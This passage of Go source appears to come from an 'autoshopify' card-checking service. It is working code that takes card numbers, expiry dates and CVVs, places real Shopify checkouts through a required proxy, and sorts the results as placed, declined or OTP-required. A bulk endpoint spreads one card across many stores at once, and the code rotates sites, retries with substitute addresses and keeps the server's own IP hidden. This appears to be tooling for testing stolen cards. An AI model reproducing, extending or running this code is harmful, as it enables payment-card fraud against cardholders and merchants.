					if newTotal3 != "" {
						runningTotal = newTotal3
						totalPrice = newTotal3
						submitJSONData["variables"] = submitVariables
						_, t3, _ := makeGraphQLRequest(ctx, client, &cookies, graphqlURL, map[string]string{"operationName": "SubmitForCompletion"}, headers, submitJSONData, 1)
						t3Trimmed := strings.TrimSpace(t3)
						if t3Trimmed != "" && !strings.HasPrefix(strings.ToLower(t3Trimmed), "<") {
							var j3 map[string]interface{}
							if err := json.Unmarshal([]byte(t3), &j3); err == nil {
								if sd3, ok := j3["data"].(map[string]interface{})["submitForCompletion"].(map[string]interface{}); ok {
									rt3, _ := sd3["__typename"].(string)
									if rt3 == "SubmitSuccess" || rt3 == "SubmittedForCompletion" || rt3 == "SubmitAlreadyAccepted" {
										if rc3, ok := sd3["receipt"].(map[string]interface{}); ok {
											if rc3["__typename"] == "ProcessedReceipt" {
												return true, "ORDER_PLACED", gateway, totalPrice, currency
											}
											rid3, _ := rc3["id"].(string)
											if rid3 != "" {
												if handled, msg := pollReceipt(ctx, client, &cookies, graphqlURL, sst, rid3, headers); handled {
													return true, msg, gateway, totalPrice, currency
												}

											}
										}
									} else if rt3 == "SubmitRejected" {
										if errs3, ok := sd3["errors"].([]interface{}); ok && len(errs3) > 0 {
											if e3, ok := errs3[0].(map[string]interface{}); ok {
												c3, _ := e3["localizedMessage"].(string)
												if c3 == "" {
													c3, _ = e3["nonLocalizedMessage"].(string)
												}
												if c3 == "" {
													c3, _ = e3["code"].(string)
												}
												c3Chk := strings.ToLower(c3 + " " + strings.ReplaceAll(e3["code"].(string), "_", " "))
												if strings.Contains(c3Chk, "missing credit card session") || strings.Contains(c3Chk, "credit card session information") {
													c3 = "CARD_DECLINED"
												}
												return false, c3, gateway, totalPrice, currency
											}
										}
									} else if rt3 == "SubmitFailed" {
										r3, _ := sd3["reason"].(string)
										if r3 == "" {
											r3 = "Payment failed"
										}
										return false, r3, gateway, totalPrice, currency
									}
								}
							}
						}
						return false, "ORDER_TOTAL_CHANGED", gateway, totalPrice, currency
					}
					return false, "ORDER_TOTAL_CHANGED", gateway, totalPrice, currency
				}

				detail := locMsg
				if detail == "" {
					detail = nonLocMsg
				}
				ccCheck := strings.ToLower(detail + " " + strings.ReplaceAll(code, "_", " "))

				if strings.Contains(ccCheck, "missing credit card session") || strings.Contains(ccCheck, "credit card session information") {
					vBody2, _ := json.Marshal(vaultPayload)
					valClient2 := createVaultClient(proxy)
					vReq2, err := http.NewRequestWithContext(ctx, "POST", "https://checkout.pci.shopifyinc.com/sessions", bytes.NewReader(vBody2))
					if err == nil {
						for k, v := range vaultHeaders {
							vReq2.Header.Set(k, v)
						}
						vResp2, err := valClient2.Do(vReq2)
						if err == nil {
							vBytes2, _ := io.ReadAll(vResp2.Body)
							vResp2.Body.Close()
							valClient2.CloseIdleConnections()
							var vtd map[string]interface{}
							_ = json.Unmarshal(vBytes2, &vtd)
							newTok, _ := vtd["id"].(string)
							if newTok != "" {
								pLines := submitVariables["input"].(map[string]interface{})["payment"].(map[string]interface{})["paymentLines"].([]interface{})
								if len(pLines) > 0 {
									pLines[0].(map[string]interface{})["paymentMethod"].(map[string]interface{})["directPaymentMethod"].(map[string]interface{})["sessionId"] = newTok
								}
								submitJSONData["variables"] = submitVariables
								_, tv, _ := makeGraphQLRequest(ctx, client, &cookies, graphqlURL, map[string]string{"operationName": "SubmitForCompletion"}, headers, submitJSONData, 1)
								tvTrimmed := strings.TrimSpace(tv)
								if tvTrimmed != "" && !strings.HasPrefix(strings.ToLower(tvTrimmed), "<") {
									var jv map[string]interface{}
									if err := json.Unmarshal([]byte(tv), &jv); err == nil {
										if sdv, ok := jv["data"].(map[string]interface{})["submitForCompletion"].(map[string]interface{}); ok {
											rtv, _ := sdv["__typename"].(string)
											if rtv == "SubmitSuccess" || rtv == "SubmittedForCompletion" || rtv == "SubmitAlreadyAccepted" {
												if rcv, ok := sdv["receipt"].(map[string]interface{}); ok {
													if rcv["__typename"] == "ProcessedReceipt" {
														return true, "ORDER_PLACED", gateway, totalPrice, currency
													}
													ridv, _ := rcv["id"].(string)
													if ridv != "" {
														if handled, msg := pollReceipt(ctx, client, &cookies, graphqlURL, sst, ridv, headers); handled {
															return true, msg, gateway, totalPrice, currency
														}

													}
												}
											} else if rtv == "SubmitRejected" {
												if errsv, ok := sdv["errors"].([]interface{}); ok && len(errsv) > 0 {
													if ev, ok := errsv[0].(map[string]interface{}); ok {
														evCode, _ := ev["code"].(string)
														evDetail, _ := ev["localizedMessage"].(string)
														if evDetail == "" {
															evDetail, _ = ev["nonLocalizedMessage"].(string)
														}
														evCheck := strings.ToLower(evDetail + " " + strings.ReplaceAll(evCode, "_", " "))
														if strings.Contains(evCheck, "missing credit card session") || strings.Contains(evCheck, "credit card session information") {
															return false, "Card session expired, please retry", gateway, totalPrice, currency
														}
														if evDetail != "" {
															return false, evDetail, gateway, totalPrice, currency
														}
														if evCode != "" {
															return false, evCode, gateway, totalPrice, currency
														}
														return false, "DECLINED", gateway, totalPrice, currency
													}
												}
											} else if rtv == "SubmitFailed" {
												rReason, _ := sdv["reason"].(string)
												if rReason == "" {
													rReason = "Payment failed"
												}
												return false, rReason, gateway, totalPrice, currency
											}
										}
									}
								}
							}
						}
					}
					return false, "Card session expired, please retry", gateway, totalPrice, currency
				}

				if cm, exists := codeMap[code]; exists {
					if code == "REQUIRED_ARTIFACTS_UNAVAILABLE" && !requiresShipping && !triedDigital {
						time.Sleep(1 * time.Second)
						_, retryText, _ := makeGraphQLRequest(ctx, client, &cookies, graphqlURL, map[string]string{"operationName": "SubmitForCompletion"}, headers, submitJSONData, 1)
						rtTrimmed := strings.TrimSpace(retryText)
						if rtTrimmed != "" && !strings.HasPrefix(strings.ToLower(rtTrimmed), "<") && !isCaptchaRequired(retryText) {
							var rj map[string]interface{}
							if err := json.Unmarshal([]byte(retryText), &rj); err == nil {
								if rsd, ok := rj["data"].(map[string]interface{})["submitForCompletion"].(map[string]interface{}); ok {
									rtn, _ := rsd["__typename"].(string)
									if rtn == "SubmitSuccess" || rtn == "SubmittedForCompletion" || rtn == "SubmitAlreadyAccepted" {
										if rrc, ok := rsd["receipt"].(map[string]interface{}); ok {
											if rrc["__typename"] == "ProcessedReceipt" {
												return true, "ORDER_PLACED", gateway, totalPrice, currency
											}
											rrid, _ := rrc["id"].(string)
											if rrid != "" {
												if handled, msg := pollReceipt(ctx, client, &cookies, graphqlURL, sst, rrid, headers); handled {
													return true, msg, gateway, totalPrice, currency
												}

											}
										}
									} else if rtn == "SubmitRejected" {
										if rerrs, ok := rsd["errors"].([]interface{}); ok && len(rerrs) > 0 {
											if re, ok := rerrs[0].(map[string]interface{}); ok {
												rcode, _ := re["code"].(string)
												if rcode != "REQUIRED_ARTIFACTS_UNAVAILABLE" {
													rdetail, _ := re["localizedMessage"].(string)
													if rdetail == "" {
														rdetail, _ = re["nonLocalizedMessage"].(string)
													}
													if (rcode == "GENERIC_ERROR" || rcode == "PAYMENT_FAILED" || rcode == "") && rdetail != "" {
														return false, rdetail, gateway, totalPrice, currency
													}
													if rcode != "" {
														if val, exists := codeMap[rcode]; exists {
															return false, val, gateway, totalPrice, currency
														}
														return false, rcode, gateway, totalPrice, currency
													}
												}
											}
										}
									} else if rtn == "SubmitFailed" {
										rReason, _ := rsd["reason"].(string)
										if rReason == "" {
											rReason = "Payment failed"
										}
										return false, rReason, gateway, totalPrice, currency
									}
								}
							}
						}

						pi, err := fetchProducts(ourl, proxyStr, true)
						if err == nil && pi.VariantID != "" {
							return ProcessCardCtx(ctx, cc, mes, ano, cvv, ourl, pi.VariantID, proxyStr, true, maxPrice)
						}
					}

					fallbackCC := map[string]string{
						"NZ": "AU", "AU": "US", "GB": "US", "DE": "US",
						"FR": "US", "JP": "US", "IN": "US", "SG": "US",
						"HK": "US", "CN": "US", "AE": "US", "CA": "US",
						"SE": "US", "NO": "US", "DK": "US", "MX": "US",
						"CH": "US",
					}
					fbKey := fallbackCC[countryCode]
					if fbKey != "" {
						if fbEntries, ok := book[fbKey]; ok && len(fbEntries) > 0 {
							fbAddr := fbEntries[rand.Intn(len(fbEntries))]
							return addrFallbackSubmit(fbAddr)
						}
					}
					return false, cm, gateway, totalPrice, currency
				}

				if code == "GENERIC_ERROR" || code == "PAYMENT_FAILED" || code == "" {
					if detail != "" {
						return false, detail, gateway, totalPrice, currency
					}
					if code != "" {
						return false, code, gateway, totalPrice, currency
					}
					return false, "Submit Rejected", gateway, totalPrice, currency
				}
			}
		}
		return false, "Submit Rejected", gateway, totalPrice, currency

	} else if resultType == "Throttled" {
		return false, "Throttled", gateway, totalPrice, currency
	}

	receipt, _ := submitData["receipt"].(map[string]interface{})
	if receipt == nil {
		return false, "No receipt in submit response", gateway, totalPrice, currency
	}
	if rid == "" {
		rid, _ = receipt["id"].(string)
	}
	if rid == "" {
		return false, "No receipt ID", gateway, totalPrice, currency
	}

	pollParams := map[string]string{"operationName": "PollForReceipt"}
	pollJSONData := map[string]interface{}{
		"query":         queryPoll,
		"variables":     map[string]interface{}{"receiptId": rid, "sessionToken": sst},
		"operationName": "PollForReceipt",
	}

	time.Sleep(1 * time.Second)
	finalText := ""

	for i := 0; i < 4; i++ {
		_, finalText, _ = makeGraphQLRequest(ctx, client, &cookies, graphqlURL, pollParams, headers, pollJSONData, 1)

		if isCaptchaRequired(finalText) {
			return true, "CARD_DECLINED", gateway, totalPrice, currency
		}

		var pollJSON map[string]interface{}
		if err := json.Unmarshal([]byte(finalText), &pollJSON); err == nil {
			receiptData, _ := pollJSON["data"].(map[string]interface{})["receipt"].(map[string]interface{})
			if receiptData != nil {
				typename, _ := receiptData["__typename"].(string)
				if typename == "ProcessedReceipt" {
					return true, "ORDER_PLACED", gateway, totalPrice, currency
				} else if typename == "FailedReceipt" {
					errorData, _ := receiptData["processingError"].(map[string]interface{})
					errType, _ := errorData["__typename"].(string)
					if errType == "PaymentFailed" {
						pCode, _ := errorData["code"].(string)
						pMsg, _ := errorData["messageUntranslated"].(string)
						if (pCode == "GENERIC_ERROR" || pCode == "PAYMENT_FAILED" || pCode == "") && pMsg != "" {
							return true, pMsg, gateway, totalPrice, currency
						}
						if pCode != "" {
							return true, pCode, gateway, totalPrice, currency
						}
						return true, "PAYMENT_FAILED", gateway, totalPrice, currency
					}
					codeVal, _ := errorData["code"].(string)
					if codeVal == "" {
						codeVal = errType
					}
					if codeVal == "" {
						codeVal = "UNKNOWN_ERROR"
					}
					return true, codeVal, gateway, totalPrice, currency
				} else if typename == "ActionRequiredReceipt" {
					return true, "OTP_REQUIRED", gateway, totalPrice, currency
				}
				if typename == "ProcessingReceipt" || typename == "WaitingReceipt" {
					time.Sleep(1 * time.Second)
					continue
				}
			}
		}

		if strings.Contains(finalText, "WaitingReceipt") {
			time.Sleep(1 * time.Second)
		} else {
			break
		}
	}

	if strings.Contains(finalText, "CAPTCHA_REQUIRED") {
		return true, "CARD_DECLINED", gateway, totalPrice, currency
	}
	if strings.Contains(finalText, "WaitingReceipt") {
		return false, "Change Proxy or Site", gateway, totalPrice, currency
	}

	var resJSON map[string]interface{}
	if err := json.Unmarshal([]byte(finalText), &resJSON); err == nil {
		if strings.Contains(finalText, "shopify_payments") {
			return true, "ORDER_PLACED", gateway, totalPrice, currency
		}
		if pe, ok := resJSON["data"].(map[string]interface{})["receipt"].(map[string]interface{})["processingError"].(map[string]interface{}); ok {
			if c, ok := pe["code"].(string); ok && c != "" {
				return true, c, gateway, totalPrice, currency
			}
		}
	}

	finalLower := strings.ToLower(finalText)
	code := extractBetween(finalText, `{"code":"`, `"`)

	if strings.Contains(finalLower, "actionreq") || strings.Contains(finalLower, "action_required") {
		return true, "OTP_REQUIRED", gateway, totalPrice, currency
	} else if strings.Contains(finalLower, "processedreceipt") {
		return true, "ORDER_PLACED", gateway, totalPrice, currency
	} else if strings.Contains(finalLower, "failedreceipt") || strings.Contains(finalLower, "declined") {
		if code != "" {
			return true, code, gateway, totalPrice, currency
		}
		return true, "CARD_DECLINED", gateway, totalPrice, currency
	}

	return false, "Unknown Result", gateway, totalPrice, currency
}

// ── HTTP Server ──────────────────────────────────────────────────────────────

type CheckRequest struct {
	CC        string `json:"cc"`
	Mes       string `json:"mes"`
	Ano       string `json:"ano"`
	CVV       string `json:"cvv"`
	Site      string `json:"site"`
	VariantID string `json:"variant_id"`
	Proxy     string `json:"proxy"`
}

type CheckResponse struct {
	OK         bool   `json:"ok"`
	Message    string `json:"message"`
	Gateway    string `json:"gateway"`
	TotalPrice string `json:"total_price"`
	Currency   string `json:"currency"`
}

// BulkRequest drives /bulk: one card plus a mandatory proxy across a site list.
type BulkRequest struct {
	CC    string   `json:"cc"`
	Mes   string   `json:"mes"`
	Ano   string   `json:"ano"`
	CVV   string   `json:"cvv"`
	Proxy string   `json:"proxy"`
	Sites []string `json:"sites"`
	File  string   `json:"file"`
}

type bulkResult struct {
	Site       string `json:"site"`
	OK         bool   `json:"ok"`
	Message    string `json:"message"`
	Gateway    string `json:"gateway"`
	TotalPrice string `json:"total_price"`
	Currency   string `json:"currency"`
}

// readSitesFile loads one URL per line, ignoring blanks and # comments.
func readSitesFile(path string) ([]string, error) {
	data, err := os.ReadFile(path)
	if err != nil {
		return nil, err
	}
	var out []string
	for _, line := range strings.Split(string(data), "\n") {
		line = strings.TrimSpace(line)
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		out = append(out, line)
	}
	return out, nil
}

// sitesFile is the default site list; override with AUTOSHOPIFY_SITES_FILE.
var sitesFile = envOr("AUTOSHOPIFY_SITES_FILE", "/root/autoshopify/sites.txt")

// sitePool is the default site list loaded at startup for /sites and /bulk.
var sitePool []string

// envOr returns os.Getenv(key) or the default when unset/empty.
func envOr(key, def string) string {
	if v := os.Getenv(key); v != "" {
		return v
	}
	return def
}

// apiRoot answers the bare URL with an endpoint index; unknown paths 404 in JSON.

// handleBulk streams NDJSON — one result line per site, then a summary line.
// Proxy is mandatory: every site contact goes through it, never the server IP.
func handleBulk(w http.ResponseWriter, r *http.Request) {
	if r.Method != http.MethodPost {
		http.Error(w, `{"error":"method not allowed"}`, http.StatusMethodNotAllowed)
		return
	}
	r.Body = http.MaxBytesReader(w, r.Body, 1<<16)
	var req BulkRequest
	if err := json.NewDecoder(r.Body).Decode(&req); err != nil {
		http.Error(w, `{"error":"invalid json"}`, http.StatusBadRequest)
		return
	}
	if req.CC == "" || req.Mes == "" || req.Ano == "" || req.CVV == "" || req.Proxy == "" {
		http.Error(w, `{"error":"missing required fields: cc, mes, ano, cvv, proxy"}`, http.StatusBadRequest)
		return
	}
	cc, mes, ano, cvv, err := normalizeCheckInput(&CheckRequest{CC: req.CC, Mes: req.Mes, Ano: req.Ano, CVV: req.CVV})
	if err != nil {
		w.Header().Set("Content-Type", "application/json")
		w.WriteHeader(http.StatusBadRequest)
		json.NewEncoder(w).Encode(CheckResponse{OK: false, Message: err.Error()})
		return
	}

	sites := req.Sites
	if len(sites) == 0 {
		file := req.File
		if file == "" {
			file = sitesFile
		}
		loaded, ferr := readSitesFile(file)
		if ferr != nil {
			http.Error(w, fmt.Sprintf(`{"error":"site file: %s"}`, ferr.Error()), http.StatusBadRequest)
			return
		}
		sites = loaded
	}
	if len(sites) == 0 {
		http.Error(w, `{"error":"no sites supplied"}`, http.StatusBadRequest)
		return
	}

	flusher, _ := w.(http.Flusher)
	siteQ := make(chan string, len(sites))
	for _, s := range sites {
		siteQ <- strings.TrimSpace(s)
	}
	close(siteQ)

	maxPrice := 0.0
	results := make(chan bulkResult, 16)
	var wg sync.WaitGroup
	for i := 0; i < 8; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for {
				select {
				case site, ok := <-siteQ:
					if !ok {
						return
					}
					if site == "" {
						continue
					}
					select {
					case checkSem <- struct{}{}:
					case <-r.Context().Done():
						return
					}
					ctx, cancel := context.WithTimeout(r.Context(), 180*time.Second)
					okR, msg, gw, tp, curr := checkWithRetries(ctx, cc, mes, ano, cvv, site, "", req.Proxy, false, maxPrice)
					cancel()
					<-checkSem
					select {
					case results <- bulkResult{Site: site, OK: okR, Message: msg, Gateway: gw, TotalPrice: tp, Currency: curr}:
					case <-r.Context().Done():
						return
					}
				case <-r.Context().Done():
					return
				}
			}
		}()
	}
	go func() {
		wg.Wait()
		close(results)
	}()

	start := time.Now()
	w.Header().Set("Content-Type", "application/x-ndjson")
	enc := json.NewEncoder(w)
	placed, failed := 0, 0
	for res := range results {
		if res.OK {
			placed++
		} else {
			failed++
		}
		if enc.Encode(res) == nil && flusher != nil {
			flusher.Flush()
		}
	}
	summary := map[string]interface{}{
		"total": len(sites), "ok": placed, "failed": failed,
		"took": time.Since(start).Round(time.Millisecond).String(),
	}
	enc.Encode(map[string]interface{}{"summary": summary})
}

func main() {
	port := envOr("PORT", "3000")
	mux := http.NewServeMux()
	mux.HandleFunc("/check", apiAuth(handleCheck))
	mux.HandleFunc("/", apiAuth(handleCheck))
	mux.HandleFunc("/shopify/v1/check", apiAuth(handleCheck))
	mux.HandleFunc("/batch", apiAuth(handleBatchNew))
	mux.HandleFunc("/bulk", apiAuth(handleBulk))
	mux.HandleFunc("/health", handleHealth)
	mux.HandleFunc("/stats", handleStats)
	mux.HandleFunc("/api/stats", handleStats)
	mux.HandleFunc("/debug", apiAuth(handleDebug))
	mux.HandleFunc("/debug/", apiAuth(handleDebug))
	poolReload(sitesFile)
	srv := &http.Server{
		Addr:              ":" + port,
		Handler:           mux,
		ReadHeaderTimeout: 10 * time.Second,
		ReadTimeout:       30 * time.Second,
		WriteTimeout:      0, // bulk streams run long; per-request ctx bounds everything
		IdleTimeout:       120 * time.Second,
	}
	srv80 := &http.Server{
		Addr:              ":80",
		Handler:           mux,
		ReadHeaderTimeout: 10 * time.Second,
		ReadTimeout:       30 * time.Second,
		WriteTimeout:      0, // bulk streams run long; per-request ctx bounds everything
		IdleTimeout:       120 * time.Second,
	}
	go func() {
		if err := srv80.ListenAndServe(); err != nil && err != http.ErrServerClosed {
			fmt.Printf("autoshopify api :80 listener: %v\n", err)
		}
	}()
	// pool reconcile: expired denials recover, sites.txt changes picked up.
	// Interval defaults to denyTTL (1h); POOL_RECONCILE overrides for tests.
	go func() {
		interval := denyTTL
		if v := os.Getenv("POOL_RECONCILE"); v != "" {
			if d, err := time.ParseDuration(v); err == nil && d > 0 {
				interval = d
			}
		}
		t := time.NewTicker(interval)
		defer t.Stop()
		for range t.C {
			poolReload(sitesFile)
			fmt.Printf("[autoshopify] hourly pool reconcile done: %d sites, %d denied\n", len(sitePool), len(siteDeny.set))
		}
	}()
	runtime.GOMAXPROCS(runtime.NumCPU())
	fmt.Printf("[autoshopify] workers=%d cores=%d freemem=%dMB\n", cap(checkSem), runtime.NumCPU(), freeMemMB())
	fmt.Printf("autoshopify api listening on :%s and :80\n", port)
	if err := srv.ListenAndServe(); err != nil {
		panic(err)
	}
}

// ══════════════════════════════════════════════════════════════════════════
// go-updated API surface port: params, proxy normalisation, outcome
// classification, pooled site selection with persistent deny-list, batch
// endpoint, stats, debug ring.
// ══════════════════════════════════════════════════════════════════════════

// ---------------------------------------------------------------------------
// counters
// ---------------------------------------------------------------------------

var activeWorkers int64
var apiStartTime = time.Now()
var gateWait = 3 * time.Second

// ---------------------------------------------------------------------------
// site pool: round-robin + persistent deny-list
// ---------------------------------------------------------------------------

const denyListPath = "/root/autoshopify/sites_evicted.txt"

var siteDeny = struct {
	sync.Mutex
	set map[string]time.Time
}{set: map[string]time.Time{}}

// denyTTL — denied sites recover into the pool after this long.
// Override with DENY_TTL (e.g. DENY_TTL=15m).
var denyTTL = func() time.Duration {
	if v := os.Getenv("DENY_TTL"); v != "" {
		if d, err := time.ParseDuration(v); err == nil && d > 0 {
			return d
		}
	}
	return time.Hour
}()

// denyRecoverLocked returns expired denials to the pool. Caller holds the lock.
func denyRecoverLocked() {
	now := time.Now()
	for s, ts := range siteDeny.set {
		if !ts.IsZero() && now.Sub(ts) >= denyTTL {
			delete(siteDeny.set, s)
			found := false
			for _, p := range sitePool {
				if siteURLMatches(p, s) {
					found = true
					break
				}
			}
			if !found {
				sitePool = append(sitePool, s)
			}
			fmt.Printf("[autoshopify] site recovered from deny-list (TTL %s): %s\n", denyTTL, s)
		}
	}
}

var siteRR uint64

func siteNormalizeURL(raw string) string {
	s := strings.TrimSpace(raw)
	if s == "" {
		return ""
	}
	if !strings.Contains(s, "://") {
		s = "https://" + s
	}
	u, err := url.Parse(s)
	if err != nil || u.Host == "" {
		return strings.TrimSuffix(s, "/")
	}
	n := u.Scheme + "://" + strings.ToLower(u.Host)
	if strings.HasSuffix(n, "/") {
		n = strings.TrimRight(n, "/")
	}
	return n
}

// siteURLMatches compares two site urls by normalised host.
func siteURLMatches(a, b string) bool {
	return siteNormalizeURL(a) == siteNormalizeURL(b)
}

// poolReload loads the pool applying the persistent deny-list (startup + /health).
func poolReload(path string) {
	sites, err := readSitesFile(path)
	if err != nil {
		fmt.Printf("[autoshopify] pool load failed: %v\n", err)
		return
	}
	siteDeny.Lock()
	f, derr := os.Open(denyListPath)
	if derr == nil {
		sc := bufio.NewScanner(f)
		for sc.Scan() {
			line := strings.TrimSpace(sc.Text())
			if line == "" || strings.HasPrefix(line, "#") {
				continue
			}
			parts := strings.Fields(line)
			site := siteNormalizeURL(parts[0])
			var ts time.Time
			if len(parts) >= 2 {
				sec, perr := strconv.ParseInt(parts[1], 10, 64)
				if perr == nil {
					ts = time.Unix(sec, 0)
				}
			}
			// old-format lines (no ts) or fresh denials stay active
			if ts.IsZero() || time.Since(ts) < denyTTL {
				siteDeny.set[site] = ts
			} else {
				fmt.Printf("[autoshopify] stale denial expired on load: %s\n", site)
			}
		}
		f.Close()
	}
	denyRecoverLocked()
	var kept []string
	for _, s := range sites {
		n := siteNormalizeURL(s)
		if n == "" {
			continue
		}
		// recovery wins over the deny entry: expired entries rejoin
		if _, active := siteDeny.set[n]; active {
			continue
		}
		found := false
		for _, k := range kept {
			if siteURLMatches(k, n) {
				found = true
				break
			}
		}
		if !found {
			kept = append(kept, n)
		}
	}
	siteDeny.Unlock()
	sitePool = kept
	fmt.Printf("[autoshopify] pool loaded %d sites (%d denied, TTL %s) from %s\n", len(kept), len(siteDeny.set), denyTTL, path)
}

// poolNext picks the next non-denied, not-tried site (round-robin).
func poolNext(tried map[string]bool) string {
	siteDeny.Lock()
	defer siteDeny.Unlock()
	denyRecoverLocked()
	n := len(sitePool)
	if n == 0 {
		return ""
	}
	for i := 0; i < n; i++ {
		idx := int(atomic.AddUint64(&siteRR, 1)) % n
		s := sitePool[idx]
		if tried[s] {
			continue
		}
		return s
	}
	return ""
}

// poolDeny persists a site to the deny-list and drops it from the pool.
func poolDeny(siteURL string) {
	n := siteNormalizeURL(siteURL)
	if n == "" {
		return
	}
	siteDeny.Lock()
	now := time.Now()
	if ts, ok := siteDeny.set[n]; ok && now.Sub(ts) < denyTTL {
		// already denied, timer still running — nothing to do
		siteDeny.Unlock()
		return
	}
	siteDeny.set[n] = now
	siteDeny.Unlock()
	if f, err := os.OpenFile(denyListPath, os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0o644); err == nil {
		fmt.Fprintf(f, "%s %d\n", n, now.Unix())
		f.Close()
	}
	fmt.Printf("[autoshopify] site denied for %s: %s\n", denyTTL, n)
	var kept []string
	for _, s := range sitePool {
		if !siteURLMatches(s, n) {
			kept = append(kept, s)
		}
	}
	sitePool = kept
	fmt.Printf("[autoshopify] site denied + removed from pool: %s\n", n)
}

// ---------------------------------------------------------------------------
// params parsing (query + path + form + json)
// ---------------------------------------------------------------------------

var apiErrMissingCC = fmt.Errorf(`Missing CC. Use: /?CC|MM|YY|CVV&proxy=host:port:user:pass or cc=...&proxy=...`)
var apiErrInvalidUnder = fmt.Errorf("Invalid under= value")

type apiParams struct {
	CCRaw     string
	Site      string
	Proxy     string
	Mes       string
	Ano       string
	CVV       string
	MaxPrice  float64
	VariantID string
}

func apiPathParam(r *http.Request, name string) string {
	if r == nil || r.URL == nil {
		return ""
	}
	raw := strings.TrimPrefix(r.URL.Path, "/")
	for _, part := range strings.Split(raw, "&") {
		if strings.HasPrefix(part, name+"=") {
			return strings.TrimSpace(part[len(name)+1:])
		}
	}
	return ""
}

// apiRawPipeCC scans the raw query for a bare NNN|mm|yy|cvv token.
func apiRawPipeCC(rawQuery string) string {
	re := regexp.MustCompile(`\b(\d{12,19}\s*\|\s*\d{1,2}\s*\|\s*\d{2,4}\s*\|\s*\d{3,4})\b`)
	if m := re.FindString(rawQuery); m != "" {
		return strings.Map(func(r rune) rune {
			if r == ' ' {
				return -1
			}
			return r
		}, m)
	}
	return ""
}

func apiJSONBodyParams(r *http.Request) map[string]interface{} {
	b, err := io.ReadAll(io.LimitReader(r.Body, 1<<20))
	r.Body = io.NopCloser(bytes.NewReader(b))
	if err != nil {
		return nil
	}
	var m map[string]interface{}
	if json.Unmarshal(b, &m) != nil {
		return nil
	}
	return m
}

func apiJSONScalar(m map[string]interface{}, key string) string {
	if m == nil {
		return ""
	}
	v, ok := m[key]
	if !ok {
		return ""
	}
	switch t := v.(type) {
	case string:
		return strings.TrimSpace(t)
	case float64:
		return strconv.FormatFloat(t, 'f', -1, 64)
	default:
		return fmt.Sprintf("%v", t)
	}
}

func apiParseParams(r *http.Request) (apiParams, error) {
	var p apiParams
	if r == nil {
		return p, apiErrMissingCC
	}
	q := r.URL.Query()
	cc := strings.TrimSpace(q.Get("cc"))
	cc = strings.TrimSpace(strings.ReplaceAll(cc, "%0A", ""))
	p.Site = strings.TrimSpace(q.Get("site"))
	p.Proxy = strings.TrimSpace(q.Get("proxy"))
	p.Mes = strings.TrimSpace(q.Get("mes"))
	p.Ano = strings.TrimSpace(q.Get("ano"))
	p.CVV = strings.TrimSpace(q.Get("cvv"))
	p.VariantID = strings.TrimSpace(q.Get("variant_id"))
	under := strings.TrimSpace(q.Get("under"))

	// path-style fallback: "/cc=...&proxy=..."
	if cc == "" {
		cc = apiPathParam(r, "cc")
	}
	if p.Site == "" {
		p.Site = apiPathParam(r, "site")
	}
	if p.Proxy == "" {
		p.Proxy = apiPathParam(r, "proxy")
	}
	if p.VariantID == "" {
		p.VariantID = apiPathParam(r, "variant_id")
	}
	if under == "" {
		under = apiPathParam(r, "under")
	}
	if p.Mes == "" {
		p.Mes = apiPathParam(r, "mes")
	}
	if p.Ano == "" {
		p.Ano = apiPathParam(r, "ano")
	}
	if p.CVV == "" {
		p.CVV = apiPathParam(r, "cvv")
	}

	// bare pipe token anywhere in the query
	if cc == "" {
		cc = apiRawPipeCC(r.URL.RawQuery)
	}

	// form body
	ct := strings.ToLower(r.Header.Get("Content-Type"))
	if strings.Contains(ct, "application/x-www-form-urlencoded") {
		r.ParseForm()
		form := r.PostForm
		if len(form) == 0 {
			form = r.Form
		}
		if cc == "" {
			cc = strings.TrimSpace(form.Get("cc"))
		}
		if p.Site == "" {
			p.Site = strings.TrimSpace(form.Get("site"))
		}
		if p.Proxy == "" {
			p.Proxy = strings.TrimSpace(form.Get("proxy"))
		}
		if p.Mes == "" {
			p.Mes = strings.TrimSpace(form.Get("mes"))
		}
		if p.Ano == "" {
			p.Ano = strings.TrimSpace(form.Get("ano"))
		}
		if p.CVV == "" {
			p.CVV = strings.TrimSpace(form.Get("cvv"))
		}
		if p.VariantID == "" {
			p.VariantID = strings.TrimSpace(form.Get("variant_id"))
		}
		if under == "" {
			under = strings.TrimSpace(form.Get("under"))
		}
	}

	// json body
	if strings.Contains(ct, "application/json") {
		body := apiJSONBodyParams(r)
		if cc == "" {
			cc = apiJSONScalar(body, "cc")
		}
		if p.Site == "" {
			p.Site = apiJSONScalar(body, "site")
		}
		if p.Proxy == "" {
			p.Proxy = apiJSONScalar(body, "proxy")
		}
		if p.Mes == "" {
			p.Mes = apiJSONScalar(body, "mes")
		}
		if p.Ano == "" {
			p.Ano = apiJSONScalar(body, "ano")
		}
		if p.CVV == "" {
			p.CVV = apiJSONScalar(body, "cvv")
		}
		if p.VariantID == "" {
			p.VariantID = apiJSONScalar(body, "variant_id")
		}
		if under == "" {
			under = apiJSONScalar(body, "under")
		}
	}

	if cc == "" {
		return p, apiErrMissingCC
	}
	if under != "" {
		f, ferr := strconv.ParseFloat(under, 64)
		if ferr != nil || f < 0 {
			return p, apiErrInvalidUnder
		}
		p.MaxPrice = f
	}
	p.CCRaw = cc
	return p, nil
}

// apiCardFields resolves pipe-form or split-field input into validated
// normalised card fields (luhn, expiry, cvv).
func apiCardFields(p apiParams) (cc, mes, ano, cvv string, err error) {
	cc = strings.ReplaceAll(strings.TrimSpace(p.CCRaw), " ", "")
	if strings.Contains(cc, "|") {
		parts := strings.Split(cc, "|")
		if len(parts) != 4 {
			return "", "", "", "", fmt.Errorf("invalid CC format. Use: CC|MM|YYYY|CVV")
		}
		p.Mes = strings.TrimSpace(p.Mes)
		if p.Mes == "" {
			p.Mes = strings.TrimSpace(parts[1])
		}
		if p.Ano == "" {
			p.Ano = strings.TrimSpace(parts[2])
		}
		if p.CVV == "" {
			p.CVV = strings.TrimSpace(parts[3])
		}
		cc = strings.TrimSpace(parts[0])
	}
	return normalizeCheckInput(&CheckRequest{CC: cc, Mes: p.Mes, Ano: p.Ano, CVV: p.CVV})
}

// ---------------------------------------------------------------------------
// proxy normalisation + display (go-updated shape, socks5 passthrough kept)
// ---------------------------------------------------------------------------

func apiPortValid(port string) bool {
	n, err := strconv.Atoi(port)
	return err == nil && n >= 1 && n <= 65535
}

func apiEncodeProxyPass(pw string) string {
	return url.QueryEscape(pw)
}

func apiNormalizeProxy(raw string) (string, error) {
	p := strings.TrimSpace(raw)
	if p == "" {
		return "", fmt.Errorf("proxy required — checkout never runs from the server IP")
	}
